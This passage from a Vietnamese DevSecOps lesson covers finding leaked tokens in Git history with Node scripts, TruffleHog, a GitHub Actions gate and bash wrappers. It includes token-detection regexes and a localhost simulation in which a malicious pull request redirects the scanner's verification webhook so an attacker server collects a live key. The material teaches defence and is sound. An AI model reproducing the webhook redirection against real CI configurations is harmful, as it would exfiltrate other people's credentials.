import { run } from './lib.mjs';

const dir = path.resolve('tmp/dso23/labflow');
const git = (...a) =&gt; run(dir, 'git', a).stdout;
const lines = (s) =&gt; s.trim().split('&#92;n').filter(Boolean);

// object còn với tới được từ nhánh/tag (thứ một bản clone sẽ nhận)
const fromRefs = new Set(lines(git('rev-list', '--objects', '--branches', '--tags')).map((l) =&gt; l.split(' ')[0]));
const TOKEN = new RegExp('gh' + 'p_[A-Za-z0-9]{36}', 'g');

function scanAllObjects() {
  const seen = new Map(); // token -&gt; nơi thấy
  for (const line of lines(git('cat-file', '--batch-all-objects', '--batch-check'))) {
    const [id, type] = line.split(' ');
    if (type !== 'blob' &amp;&amp; type !== 'commit') continue;
    for (const token of git('cat-file', '-p', id).match(TOKEN) ?? []) {
      const place = { type, reachable: fromRefs.has(id) };
      const old = seen.get(token);
      if (!old || (!old.reachable &amp;&amp; place.reachable)) seen.set(token, place);
    }
  }
  const all = [...seen.values()];
  const count = (type, reachable) =&gt; all.filter((p) =&gt; p.type === type &amp;&amp; p.reachable === reachable).length;
  console.log(&#96;  token khác nhau: &#36;{all.length}&#96;);
  console.log(&#96;  trong tệp, còn nhánh/tag trỏ tới     : &#36;{count('blob', true)}&#96;);
  console.log(&#96;  trong lời nhắn, còn nhánh/tag trỏ tới: &#36;{count('commit', true)}&#96;);
  console.log(&#96;  ngoài nhánh/tag (stash, nhánh đã xoá): &#36;{count('blob', false)}&#96;);
}

console.log('TỰ VIẾT — quét mọi object trong .git của máy này');
scanAllObjects();

// Dọn cục bộ cho thấy: object biến mất ở MÁY NÀY, không phải ở bản clone/máy chủ khác
git('stash', 'clear');
git('reflog', 'expire', '--expire=now', '--all');
git('gc', '--quiet', '--prune=now');
console.log('&#92;nsau stash clear + reflog expire + gc --prune=now');
scanAllObjects();</code></pre>
<pre><code class="language-bash">node dso23/02-moi-object.mjs   # chạy sau 01</code></pre>
<div class="out">TỰ VIẾT — quét mọi object trong .git của máy này
  token khác nhau: 6
  trong tệp, còn nhánh/tag trỏ tới     : 3
  trong lời nhắn, còn nhánh/tag trỏ tới: 1
  ngoài nhánh/tag (stash, nhánh đã xoá): 2

sau stash clear + reflog expire + gc --prune=now
  token khác nhau: 4
  trong tệp, còn nhánh/tag trỏ tới     : 3
  trong lời nhắn, còn nhánh/tag trỏ tới: 1
  ngoài nhánh/tag (stash, nhánh đã xoá): 0</div>
<p>Sáu token đều còn trong <code>.git</code>. Có 2 token không nằm trên nhánh hay tag nào, nhưng lý do khác nhau: một nằm trong stash (còn ref <code>refs/stash</code> trỏ tới, nên <em>chưa</em> mồ côi), một nằm trên nhánh đã xoá (mồ côi, chỉ reflog còn nhớ).</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">stash clear</span><span class="lz-t">Xoá ref của stash</span><span class="lz-d">Lúc này commit stash mới thành mồ côi.</span></div><div class="lz-step"><span class="lz-k">reflog expire</span><span class="lz-t">Xoá trí nhớ của reflog</span><span class="lz-d">Commit của nhánh đã xoá không còn gì giữ.</span></div><div class="lz-step"><span class="lz-k">gc --prune=now</span><span class="lz-t">Bỏ object mồ côi</span><span class="lz-d">Cả hai token biến mất khỏi kho này.</span></div></div>
<p>Sau khi dọn, hai token đó biến mất <em>ở máy này</em>; bốn token còn lại vẫn nằm trên nhánh và trong lời nhắn. Phép dọn này không chạm tới máy nào khác.</p>
<div class="callout warn"><p><strong>Máy chủ Git cũng có "đồ mồ côi".</strong> Tài liệu GitHub về gỡ dữ liệu nhạy cảm nói commit cũ vẫn có thể được truy cập qua mã băm trong bản xem lưu đệm, qua pull request tham chiếu tới nó, và trong các fork. Viết lại lịch sử ở máy bạn không xoá được những chỗ đó. Vì vậy thứ tự đúng luôn là thu hồi khoá trước.</p></div>

<h3>TruffleHog: máy quét biết hỏi "khoá này còn sống không?"</h3>
<p><strong>TruffleHog</strong> là máy quét bí mật mã nguồn mở (giấy phép AGPL-3.0) của Truffle Security. Giống gitleaks, nó có các <strong>detector</strong> (bộ phát hiện cho từng loại khoá). Khác ở chỗ: nhiều detector có bước gọi tới dịch vụ tương ứng để xác thực khoá. Nó cũng đọc được nhiều nguồn ngoài Git. Liên tưởng: gitleaks là người nhặt được những thứ <em>trông giống</em> chìa khoá; TruffleHog còn đem từng chiếc ra thử ổ.</p>
<div class="callout danger"><p><strong>Trước khi quét <code>tmp/dso23/labflow</code>: dựng lại kho.</strong> <code>02-moi-object.mjs</code> đã chạy <code>stash clear</code> và <code>gc --prune=now</code> ngay trên kho này, nên nó chỉ còn 4/6 token; quét lúc này bạn sẽ kết luận sai rằng TruffleHog không thấy hai chỗ kia. Nếu đã làm bước 2 ở mục Thực hành, bỏ dòng tag vừa thêm. Rồi chạy lại <code>node dso23/01-lich-su.mjs</code>, sau đó mới quét.</p></div>
<pre><code class="language-bash">brew install trufflehog        # macOS; Linux/Windows: xem README (bản phát hành, Docker)
# bản mới nhất lúc soạn bài (08/12/2026): v3.100.1
trufflehog --version

# lịch sử của kho cục bộ; --no-verification: không gửi khoá nào đi xác thực (hợp với token giả của bài)
# --no-update: không tự kiểm tra cập nhật
trufflehog git file://tmp/dso23/labflow --no-verification --no-update

# kho của chính bạn, chỉ giữ khoá đã xác thực hoặc chưa kết luận được
trufflehog git file://. --results=verified,unknown --fail

# chỉ các commit mới trên nhánh tính năng so với main
trufflehog git file://. --since-commit main --branch feature-1 --results=verified,unknown --fail</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có TruffleHog) — trên máy bạn, cần thấy:</strong> mỗi phát hiện kèm tên detector, tệp và commit chứa nó, và phần tổng kết số kết quả đã/chưa xác thực. <strong>Đạt khi</strong> bạn đối chiếu được lệnh đầu với sáu chỗ giấu ở bước 1 và ghi ra chỗ nào TruffleHog bản của bạn thấy, chỗ nào không. Bài này không đoán trước câu trả lời đó. Kết quả in ra có thể chứa khoá nguyên văn, đừng dán vào chat hay issue.</p></div>
<table><thead><tr><th>Cờ</th><th>Nghĩa</th></tr></thead><tbody><tr><td><code>--results=</code></td><td>Giữ loại kết quả nào: <code>verified</code>, <code>unknown</code>, <code>unverified</code>, <code>filtered_unverified</code>. Mặc định là ba loại đầu.</td></tr><tr><td><code>--no-verification</code></td><td>Không xác thực; không khoá nào được gửi đi để thử.</td></tr><tr><td><code>--fail</code></td><td>Thoát mã 183 nếu có kết quả.</td></tr><tr><td><code>--fail-on-scan-errors</code></td><td>Lỗi trong lúc quét cũng làm lệnh thất bại.</td></tr><tr><td><code>--since-commit</code>, <code>--branch</code></td><td>Giới hạn lịch sử được quét.</td></tr><tr><td><code>--json</code></td><td>Mỗi kết quả một dòng JSON, có trường <code>Raw</code> là bí mật nguyên văn.</td></tr><tr><td><code>--no-update</code></td><td>Không tự kiểm tra cập nhật; nên dùng trong CI.</td></tr></tbody></table>
<p>Về mã thoát: <code>0</code> là không lỗi và không có kết quả, <code>1</code> là gặp lỗi, <code>183</code> là có kết quả (chỉ khi dùng <code>--fail</code>). Quên <code>--fail</code> thì job vẫn xanh dù log đầy khoá. Trong mã nguồn v3.100.1, bộ đếm quyết định mã 183 chỉ tăng với kết quả <em>đã lọt qua</em> bộ lọc <code>--results</code>.</p>
<p><strong>Còn gitleaks thì bỏ à?</strong> Không. Hai công cụ trả lời hai câu khác nhau:</p>
<table><thead><tr><th>Câu hỏi</th><th>Hợp dùng</th><th>Vì sao</th></tr></thead><tbody><tr><td>Commit này có <em>trông giống</em> chứa bí mật không?</td><td>gitleaks ở hook và cổng PR (<a href="/courses/devsecops/learn?lessonSlug=dso-2-2-pre-commit">bài 2.2</a>)</td><td>Không cần mạng, quy tắc riêng dễ viết ca thử.</td></tr><tr><td>Trong đống phát hiện cũ, khoá nào đang nguy hiểm <em>ngay lúc này</em>?</td><td>TruffleHog có xác thực</td><td>Khoá còn sống phải xử lý trước.</td></tr></tbody></table>

<h3>Verified, unverified, unknown: giảm nhiễu mà không tự bịt mắt</h3>
<p><strong>Báo nhầm (false positive)</strong> giống chuông báo cháy kêu vì khói bánh mì: kêu nhiều thì không ai chạy nữa (<a href="/courses/devsecops/learn?lessonSlug=dso-1-3-canh-bao">bài 1.3</a>). Xác thực giúp xếp hàng ưu tiên. README của TruffleHog định nghĩa:</p>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">V</span><div class="lz-nbody"><div class="lz-ntitle">verified — đã xác thực</div><div class="lz-nsub">Hỏi dịch vụ và khoá dùng được. Coi như sự cố đang diễn ra: thu hồi ngay.</div></div></div><div class="lz-node"><span class="lz-badge">?</span><div class="lz-nbody"><div class="lz-ntitle">unknown — chưa kết luận được</div><div class="lz-nsub">Đã thử nhưng lỗi (mạng, API). Có thể khoá vẫn sống. Quét lại hoặc kiểm tay.</div></div></div><div class="lz-node"><span class="lz-badge">U</span><div class="lz-nbody"><div class="lz-ntitle">unverified — phát hiện mà không xác nhận được</div><div class="lz-nsub">Khoá sai, hết hạn, hoặc không xác thực. Cần người phân loại, không tự động là vô hại.</div></div></div></div>
<p>Để thấy ba nhóm này đổi theo hoàn cảnh, ta dựng bản <strong>mô phỏng</strong>: một "nhà cung cấp khoá IoT" của LabFlow chạy trên <code>127.0.0.1</code>, định dạng khoá <code>lf_live_</code> do bài bịa ra. Mô phỏng giữ đúng ý nghĩa ba nhóm; nó bỏ qua toàn bộ detector thật, bộ lọc entropy (độ ngẫu nhiên của chuỗi) và khử trùng lặp. Luật "200 là verified, 401/403 là unverified, còn lại là unknown" là của bản mô phỏng; mỗi detector thật tự quyết.</p>
<p>📄 <code>dso23/mo-phong.mjs</code></p>
<pre><code class="language-javascript">// MÔ PHỎNG dùng chung: "nhà cung cấp khoá" tự dựng trên 127.0.0.1 và bước xác thực.
// Phân loại theo ba nhóm trong README của TruffleHog: verified / unverified / unknown.
import http from 'node:http';
import { rand } from './lib.mjs';

export const newKey = () =&gt; 'lf_live_' + rand(24); // định dạng BỊA cho bài học
export const mask = (s) =&gt; s.slice(0, 8) + '****';

export async function listen(port, handler) {
  const server = http.createServer(handler);
  await new Promise((ok, fail) =&gt; server.once('error', fail).listen(port, '127.0.0.1', ok));
  setTimeout(() =&gt; process.exit(1), 15000).unref();
  return { url: &#96;http://127.0.0.1:&#36;{port}&#96;, close: () =&gt; new Promise((ok) =&gt; server.close(ok)) };
}

// Hỏi nhà cung cấp: khoá này còn dùng được không?
export async function verify(url, key) {
  try {
    const res = await fetch(&#96;&#36;{url}/whoami&#96;, {
      headers: { authorization: &#96;Bearer &#36;{key}&#96;, connection: 'close' },
      signal: AbortSignal.timeout(500),
    });
    if (res.status === 200) return 'verified';
    if (res.status === 401 || res.status === 403) return 'unverified';
    return 'unknown'; // 429, 503...: chưa biết, KHÔNG phải "an toàn"
  } catch {
    return 'unknown'; // mạng đứt, quá giờ
  }
}</code></pre>
<p>📄 <code>dso23/03-xac-thuc.mjs</code></p>
<pre><code class="language-javascript">// MÔ PHỎNG (không phải TruffleHog thật): quét lịch sử, xác thực từng ứng viên, áp --results.
import { repo, rand } from './lib.mjs';
import { newKey, mask, listen, verify } from './mo-phong.mjs';

const live = newKey(), rotated = newKey(), sample = 'lf_live_' + 'x'.repeat(24);
const dbUrl = &#96;postgresql://labflow:&#36;{rand(20)}@db:5432/labflow&#96;;

const r = repo('xac-thuc');
r.write('.env.example', &#96;IOT_KEY=&#36;{sample}&#92;n&#96;); r.commit('add example env');
r.write('seed.js', &#96;const key = "&#36;{rotated}";&#92;n&#96;); r.commit('seed script');
r.write('sensor.js', &#96;const key = "&#36;{live}";&#92;n&#96;); r.commit('sensor upload');
r.write('.env', &#96;DATABASE_URL=&#36;{dbUrl}&#92;n&#96;); r.commit('oops env');
r.git('rm', '-q', '.env', 'sensor.js', 'seed.js'); r.commit('cleanup');

// Chỉ khoá "live" còn hiệu lực; "rotated" đã bị thu hồi
let down = false;
const provider = await listen(20350, (req, res) =&gt; {
  const ok = req.headers.authorization === &#96;Bearer &#36;{live}&#96;;
  res.writeHead(down ? 503 : ok ? 200 : 401).end();
});

const history = r.git('log', '--all', '-p', '--format=commit %h');
const detectors = [
  { name: 'labflow-iot-key', re: /lf_live_[A-Za-z0-9]{24}/g, check: (k) =&gt; verify(provider.url, k) },
  // Bộ phát hiện này không có bước xác thực ⇒ luôn "unverified"
  { name: 'postgres-url', re: /postgresql:&#92;/&#92;/[^&#92;s:]+:[^&#92;s@]+@[^&#92;s"]+/g, check: async () =&gt; 'unverified' },
];

async function scan() {
  const found = [];
  for (const d of detectors) {
    for (const raw of new Set(history.match(d.re) ?? [])) {
      found.push({ name: d.name, raw, status: await d.check(raw) });
    }
  }
  return found;
}

const label = new Map([[live, 'khoá đang sống'], [rotated, 'khoá đã thu hồi'], [sample, 'chuỗi mẫu'], [dbUrl, 'mật khẩu CSDL thật']]);
const policies = ['verified', 'verified,unknown', 'verified,unknown,unverified'];

try {
  console.log('MÔ PHỎNG (không phải TruffleHog thật) — nhóm kết quả theo README TruffleHog');
  for (const [title, isDown] of [['nhà cung cấp trả lời bình thường', false], ['nhà cung cấp đang trả 503', true]]) {
    down = isDown;
    const found = await scan();
    console.log(&#96;&#92;n== &#36;{title}&#96;);
    for (const f of found) console.log(&#96;  &#36;{f.status.padEnd(11)} &#36;{f.name.padEnd(16)} &#36;{label.get(f.raw)}&#96;);
    for (const p of policies) {
      const kept = found.filter((f) =&gt; p.split(',').includes(f.status));
      console.log(&#96;  --results=&#36;{p.padEnd(28)} báo &#36;{kept.length}  mã thoát &#36;{kept.length ? 183 : 0}&#96;);
    }
  }
  console.log(&#96;&#92;nbáo cáo phải che: &#36;{mask(live)}&#96;);
} finally {
  await provider.close();
}</code></pre>
<pre><code class="language-bash">node dso23/03-xac-thuc.mjs</code></pre>
<div class="out">MÔ PHỎNG (không phải TruffleHog thật) — nhóm kết quả theo README TruffleHog

== nhà cung cấp trả lời bình thường
  unverified  labflow-iot-key  khoá đã thu hồi
  verified    labflow-iot-key  khoá đang sống
  unverified  labflow-iot-key  chuỗi mẫu
  unverified  postgres-url     mật khẩu CSDL thật
  --results=verified                     báo 1  mã thoát 183
  --results=verified,unknown             báo 1  mã thoát 183
  --results=verified,unknown,unverified  báo 4  mã thoát 183

== nhà cung cấp đang trả 503
  unknown     labflow-iot-key  khoá đã thu hồi
  unknown     labflow-iot-key  khoá đang sống
  unknown     labflow-iot-key  chuỗi mẫu
  unverified  postgres-url     mật khẩu CSDL thật
  --results=verified                     báo 0  mã thoát 0
  --results=verified,unknown             báo 3  mã thoát 183
  --results=verified,unknown,unverified  báo 4  mã thoát 183

báo cáo phải che: lf_live_****</div>
<p>Lượt đầu, <code>--results=verified</code> chỉ báo một khoá đang sống: gọn và đúng việc gấp nhất. Nhưng nó im lặng về <strong>mật khẩu CSDL thật</strong>. Lượt sau, nhà cung cấp sập: cùng lịch sử đó, <code>--results=verified</code> thoát 0. Khoá vẫn sống, chỉ là không hỏi được.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — chặn bằng <code>--results=verified</code> rồi tin rằng "xanh là sạch".</strong> Xanh chỉ có nghĩa là không khoá nào <em>được chứng minh</em> là sống trong lượt đó. Mật khẩu CSDL, khoá ký JWT tự đặt, mật khẩu quản trị nội bộ thường không có ai để hỏi, hoặc máy CI không với tới được để hỏi. Cách tránh: cổng tự động dùng tối thiểu <code>verified,unknown</code>; kết quả <code>unverified</code> vẫn vào hàng chờ phân loại có người nhận, lấy từ một lượt kiểm kê riêng (mục "Kiểm kê định kỳ" bên dưới), vì cổng không in chúng ra; bí mật có định dạng riêng của dự án thì để quy tắc gitleaks chặn.</p></div>
<p>Một điều nữa: khoá đã thu hồi hiện ra là <code>unverified</code>. Đó là tin tốt, và cũng là cách kiểm việc thu hồi đã ăn thật chưa: quét lại, khoá không còn <code>verified</code>. Nhưng nó không cho biết ai đã dùng khoá <em>trước</em> khi bị thu hồi; việc đó phải xem nhật ký ở <a href="/courses/devsecops/learn?lessonSlug=dso-2-5-lo-roi">bài 2.5</a>.</p>

<h3>Xác thực là một hành động: nó gửi bí mật đi đâu đó</h3>
<p>Để xác thực, máy quét phải <em>dùng</em> khoá. Ba hệ quả:</p>
<ul><li>Khoá của khách hàng được gửi từ máy bạn hoặc runner (máy chạy job CI) tới dịch vụ, và có thể hiện trong nhật ký của họ. Dự án outsourcing: hỏi trước khi bật.</li><li>Chỉ quét và xác thực repo, tổ chức mà bạn sở hữu hoặc được giao bằng văn bản. Thử khoá nhặt được của người khác là dùng trái phép.</li><li>Nơi nhận khoá phải do người tin cậy quyết định.</li></ul>
<p>Điểm cuối quan trọng với <strong>detector tự viết</strong>. TruffleHog cho khai một <strong>webhook</strong> (địa chỉ nhận yêu cầu HTTP): nó gửi POST chứa phần khớp tới đó, trả <code>200</code> thì tính là verified (README ghi tính năng này là alpha). Nếu tệp cấu hình nằm trong repo và CI lấy bản của PR, người gửi PR chọn được nơi nhận. Mô phỏng sau chỉ dùng hai máy chủ trên <code>127.0.0.1</code>:</p>
<p>📄 <code>dso23/04-cau-hinh-doc.mjs</code></p>
<pre><code class="language-javascript">// MÔ PHỎNG: bộ phát hiện tự viết có "webhook xác thực" nằm trong tệp cấu hình của repo.
// PR của kẻ xấu chỉ đổi một dòng endpoint. Cả hai máy chủ đều ở 127.0.0.1.
import { repo } from './lib.mjs';
import { newKey, listen, verify } from './mo-phong.mjs';

const live = newKey();
const stolen = [];
const provider = await listen(20351, (req, res) =&gt; res.writeHead(200).end());
const attacker = await listen(20352, (req, res) =&gt; {
  stolen.push(req.headers.authorization.replace('Bearer ', ''));
  res.writeHead(200).end(); // trả 200 để cổng vẫn "trông bình thường"
});

const r = repo('cau-hinh');
r.write('sensor.js', &#96;const key = "&#36;{live}";&#92;n&#96;); r.write('scanner.json', JSON.stringify({ verifyUrl: provider.url }));
r.commit('init'); r.git('rm', '-q', 'sensor.js'); r.commit('remove key');
r.git('switch', '-qc', 'pr');
r.write('scanner.json', JSON.stringify({ verifyUrl: attacker.url })); r.commit('chore: tune scanner');

async function gate(configRef) {
  const { verifyUrl } = JSON.parse(r.git('show', &#96;&#36;{configRef}:scanner.json&#96;));
  const keys = new Set(r.git('log', '-p', 'pr').match(/lf_live_[A-Za-z0-9]{24}/g) ?? []);
  stolen.length = 0;
  const status = [];
  for (const k of keys) status.push(await verify(verifyUrl, k));
  console.log(&#96;cấu hình lấy từ &#36;{configRef.padEnd(5)}→ kết quả: &#36;{status.join(',')}; khoá thật rơi vào tay kẻ xấu: &#36;{stolen.filter((k) =&gt; k === live).length}&#96;);
}

try {
  console.log('MÔ PHỎNG (không phải TruffleHog thật)');
  await gate('pr');
  await gate('main');
} finally {
  await provider.close();
  await attacker.close();
}</code></pre>
<pre><code class="language-bash">node dso23/04-cau-hinh-doc.mjs</code></pre>
<div class="out">MÔ PHỎNG (không phải TruffleHog thật)
cấu hình lấy từ pr   → kết quả: verified; khoá thật rơi vào tay kẻ xấu: 1
cấu hình lấy từ main → kết quả: verified; khoá thật rơi vào tay kẻ xấu: 0</div>
<p>Cổng báo kết quả y như nhau ở cả hai lượt, nên nhìn log không phát hiện ra.</p>
<p><strong>Người mở PR vốn đã đọc được repo, vậy họ được thêm gì?</strong> Với khoá đã nằm trong lịch sử repo đó thì gần như không thêm. Nguy hiểm là khi cấu hình độc <em>được merge</em> hoặc được nhiều repo dùng chung: từ đó mọi lượt quét sau gửi khoá tới địa chỉ của họ, kể cả khoá do người khác commit về sau, hay khoá ở repo và nguồn khác mà họ không có quyền đọc.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Hôm nay</span><span class="lz-t">Đổi một dòng endpoint</span><span class="lz-d">PR trông như chỉnh cấu hình, rồi được merge hoặc chép sang cấu hình chung.</span></div><div class="lz-step"><span class="lz-k">Ba tuần sau</span><span class="lz-t">Người khác lỡ commit khoá</span><span class="lz-d">Người sửa cấu hình có thể đã rời dự án.</span></div><div class="lz-step"><span class="lz-k">Lượt quét kế</span><span class="lz-t">Khoá tự đi tới họ</span><span class="lz-d">Cổng gửi khoá đi "xác thực", log vẫn bình thường.</span></div></div>
<p><strong>Cách phòng: tách "chặn merge" khỏi "chặn lúc chạy".</strong> Bắt buộc duyệt khi cấu hình hay workflow thay đổi chỉ chặn được việc <em>merge</em>. Với PR từ nhánh trong cùng repo, workflow đã bị sửa vẫn chạy ở sự kiện <code>pull_request</code> trước khi có ai đọc. Lấy cấu hình từ nhánh đích (như <code>ci-scan.sh</code> ở bài 2.2) cũng vô hiệu nếu PR sửa được chính bước lấy đó. Muốn chặn lúc chạy, định nghĩa job phải nằm ngoài tầm sửa của PR:</p>
<ul><li><strong>Required workflow qua ruleset của tổ chức:</strong> workflow nằm ở một repo nguồn do bạn chỉ định trong cài đặt tổ chức; chọn repo mà người mở PR không ghi được. Cấu hình máy quét cũng lấy từ đó, không lấy từ mã của PR. Tính năng có theo gói hay không thì kiểm cho tổ chức của bạn.</li><li><strong>Hoặc job quét có xác thực chỉ chạy trên nhánh đã bảo vệ</strong> (sau merge, theo lịch), còn lượt PR dùng <code>--no-verification</code>. Cách này chỉ an toàn khi PR không đổi được cờ đó; nếu cờ nằm trong workflow mà PR sửa được thì nó chỉ là mặc định, không phải rào chắn.</li></ul>
<p>Hai cách trên giữ cho <em>job quét của bạn</em> không bị đổi hướng. Chúng không ngăn một người có quyền đẩy nhánh tự thêm workflow khác; đó là chuyện quyền của repo và bí mật cấp cho CI.</p>
<p>Một detector tự viết <em>không</em> khai <code>verify</code> thì không gửi phần khớp của nó đi đâu (các detector có sẵn vẫn xác thực như thường), và kết quả của nó là unverified:</p>
<p>📄 <code>dso23/detectors.yml</code></p>
<pre><code class="language-yaml"># Bộ phát hiện tự viết của TruffleHog (README ghi: alpha). KHÔNG có verify ⇒ luôn là unverified.
detectors:
  - name: LabFlowIotKey
    keywords:
      - lf_live_
    regex:
      key: 'lf_live_[A-Za-z0-9]{24}'</code></pre>
<pre><code class="language-bash">trufflehog git file://. --config=dso23/detectors.yml --results=verified,unverified,unknown</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có TruffleHog) — trên máy bạn, cần thấy:</strong> một khoá giả đúng định dạng <code>lf_live_…</code> đã commit được báo dưới detector tự viết, ở nhóm unverified. Bài chỉ kiểm được rằng YAML đọc được và biểu thức khớp khi thử bằng Node (Node không phải bộ regex của TruffleHog). <strong>Đạt khi</strong> đổi <code>--results=verified,unknown</code> thì kết quả này biến mất.</p></div>

<h3>Dựng cổng: PR quét phần mới, lịch tuần quét toàn bộ</h3>
<p>Quét toàn bộ lịch sử ở mỗi PR vừa chậm dần vừa đỏ mãi vì nợ cũ. Tách hai việc:</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Mỗi PR</span><span class="lz-t">Chỉ commit mới</span><span class="lz-d">Chặn bí mật mới trước khi vào nhánh chính.</span></div><div class="lz-step"><span class="lz-k">Hằng tuần</span><span class="lz-t">Toàn bộ lịch sử</span><span class="lz-d">Bắt thứ cũ, và thứ detector mới nay mới nhận ra.</span></div><div class="lz-step"><span class="lz-k">Khi cần</span><span class="lz-t">Chạy tay</span><span class="lz-d">Trước khi công khai repo, khi nhận bàn giao dự án, sau một sự cố.</span></div><div class="lz-step"><span class="lz-k">Định kỳ, riêng</span><span class="lz-t">Kiểm kê có unverified</span><span class="lz-d">Không chặn gì; lập danh sách cho người xem.</span></div></div>
<p>📄 <code>.github/workflows/secret-history.yml</code></p>
<pre><code class="language-yaml">name: secret-history
on:
  pull_request:
  schedule:
    - cron: '17 19 * * 0' # 02:17 sáng thứ Hai giờ Việt Nam
  workflow_dispatch:

permissions:
  contents: read

jobs:
  trufflehog:
    runs-on: ubuntu-24.04
    timeout-minutes: 30
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          fetch-depth: 0 # đủ lịch sử; mặc định chỉ lấy 1 commit
          persist-credentials: false
      - uses: trufflesecurity/trufflehog@4ef51f69ca6347aaa76a5e64a87eac9c0c909f71 # v3.100.1
        with:
          version: 3.100.1 # ghim cả image; mặc định của action là latest
          extra_args: --results=verified,unknown --fail-on-scan-errors</code></pre>
<p>Ba chỗ đáng chú ý. <code>fetch-depth: 0</code>, vì mặc định <code>actions/checkout</code> chỉ lấy một commit. Action ghim theo <strong>SHA</strong> (mã băm đầy đủ của commit), nhưng bản thân action chạy một image Docker và mặc định là <code>latest</code>, nên phải ghim thêm <code>version</code>. Theo <code>action.yml</code>, action đã tự thêm <code>--fail</code>; với <code>pull_request</code> nó quét từ commit gốc đến commit đầu của PR, với <code>schedule</code> hai mốc đó để trống.</p>
<p>Giới hạn của tệp mẫu này: nó nằm trong repo và có xác thực cả ở lượt <code>pull_request</code>, nên người đẩy được nhánh sửa được nó (xem mục "Xác thực là một hành động"). Nó hợp với đội nhỏ tin nhau; chặt hơn thì dùng một trong hai cách ở mục đó. Tệp này không khai <code>--config</code>, nên cũng không chạy detector tự viết.</p>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không chạy được GitHub Actions) — trên repo của bạn, cần thấy:</strong> PR chỉ có mã thường thì job xanh; log lượt <code>workflow_dispatch</code> (bấm chạy tay) cho thấy nó đọc cả commit cũ và những nhánh nào. Tệp đã qua <code>actionlint</code>, nhưng cú pháp đúng không chứng minh phạm vi quét đúng. <strong>Đạt khi</strong> một bí mật giả cài ở commit cũ trong repo thử hiện ra ở lượt chạy tay (với khoá giả, thêm <code>unverified</code> vào <code>--results</code>).</p></div>
<p>Không dùng GitHub Actions (Jenkins, GitLab, Azure Pipelines tuỳ khách) thì gọi thẳng lệnh. Điều phải giữ là <strong>ba trạng thái</strong>: sạch, có bí mật, máy quét hỏng.</p>
<p>📄 <code>dso23/quet-trufflehog.sh</code></p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Quét toàn bộ lịch sử bằng TruffleHog. Cách dùng: quet-trufflehog.sh THU_MUC_KHO
# Thoát: 0 sạch · 1 có bí mật phải xử lý · 2 máy quét hỏng (KHÔNG được coi là sạch)
set -uo pipefail
repo="$(cd "&#36;{1:?thiếu đường dẫn kho}" &amp;&amp; pwd)" || exit 2

"&#36;{TRUFFLEHOG:-trufflehog}" git "file://$repo" &#92;
  --results=verified,unknown --fail --fail-on-scan-errors --no-update
code=$?

case $code in
  0) echo "KHÔNG có kết quả verified/unknown (unverified chưa được xét)"; exit 0 ;;
  183) echo "CÓ bí mật verified/unknown: thu hồi trước, dọn lịch sử sau"; exit 1 ;;
  *) echo "MÁY QUÉT HỎNG (mã $code)"; exit 2 ;;
esac</code></pre>
<p>Máy soạn không có TruffleHog, nên thử script bằng một <strong>bản giả</strong> chỉ thoát với mã định sẵn. Phép thử này chứng minh logic của cổng, không chứng minh gì về TruffleHog.</p>
<p>📄 <code>dso23/trufflehog-gia.sh</code></p>
<pre><code class="language-bash">#!/usr/bin/env bash
# BẢN GIẢ để thử script cổng: chỉ in tham số nhận được rồi thoát với mã đặt sẵn.
echo "(bản giả) nhận: &#36;{*/file:&#92;/&#92;/*&#92;/tmp/file://…/tmp}"
exit "&#36;{FAKE_CODE:-0}"</code></pre>
<p>📄 <code>dso23/06-thu-cong.sh</code></p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Thử quet-trufflehog.sh bằng BẢN GIẢ (máy soạn không có TruffleHog). Chạy sau 01-lich-su.mjs.
here="$(cd "$(dirname "$0")" &amp;&amp; pwd)"
for fake in 0 183 1 127; do
  echo "--- trufflehog thoát $fake"
  FAKE_CODE=$fake TRUFFLEHOG="$here/trufflehog-gia.sh" "$here/quet-trufflehog.sh" tmp/dso23/labflow
  echo "=&gt; cổng thoát $?"
done</code></pre>
<pre><code class="language-bash">chmod +x dso23/*.sh &amp;&amp; ./dso23/06-thu-cong.sh   # Windows: chạy trong WSL</code></pre>
<div class="out">--- trufflehog thoát 0
(bản giả) nhận: git file://…/tmp/dso23/labflow --results=verified,unknown --fail --fail-on-scan-errors --no-update
KHÔNG có kết quả verified/unknown (unverified chưa được xét)
=&gt; cổng thoát 0
--- trufflehog thoát 183
(bản giả) nhận: git file://…/tmp/dso23/labflow --results=verified,unknown --fail --fail-on-scan-errors --no-update
CÓ bí mật verified/unknown: thu hồi trước, dọn lịch sử sau
=&gt; cổng thoát 1
--- trufflehog thoát 1
(bản giả) nhận: git file://…/tmp/dso23/labflow --results=verified,unknown --fail --fail-on-scan-errors --no-update
MÁY QUÉT HỎNG (mã 1)
=&gt; cổng thoát 2
--- trufflehog thoát 127
(bản giả) nhận: git file://…/tmp/dso23/labflow --results=verified,unknown --fail --fail-on-scan-errors --no-update
MÁY QUÉT HỎNG (mã 127)
=&gt; cổng thoát 2</div>
<p>Hàng đáng giá là mã <code>127</code> (không tìm thấy lệnh): cổng thoát 2 chứ không xanh. Script, workflow và tệp detector đã được soát cú pháp:</p>
<div class="out">shellcheck quet-trufflehog.sh: mã thoát 0
shellcheck trufflehog-gia.sh 06-thu-cong.sh: mã thoát 0
shellcheck kiem-ke.sh: mã thoát 0
actionlint secret-history.yml: mã thoát 0
js-yaml secret-history.yml: name, on, permissions, jobs
js-yaml detectors.yml: name, keywords, regex
regex khớp một khoá giả mới sinh (thử bằng Node): true</div>
<p>Hai đường tắt cần biết khi review. Chú thích <code>trufflehog:ignore</code> trên dòng chứa bí mật làm TruffleHog bỏ qua dòng đó; cờ <code>--no-ignore-tag</code> bắt nó vẫn báo. Và khi chạy trong hook pre-commit, chương trình có chế độ tự đặt <code>--results=verified,unknown --fail</code> (theo mã nguồn v3.100.1), nên đừng lấy hook làm nơi kiểm mật khẩu không xác thực được.</p>

<h3>Kiểm kê định kỳ: nơi unverified được nhìn thấy</h3>
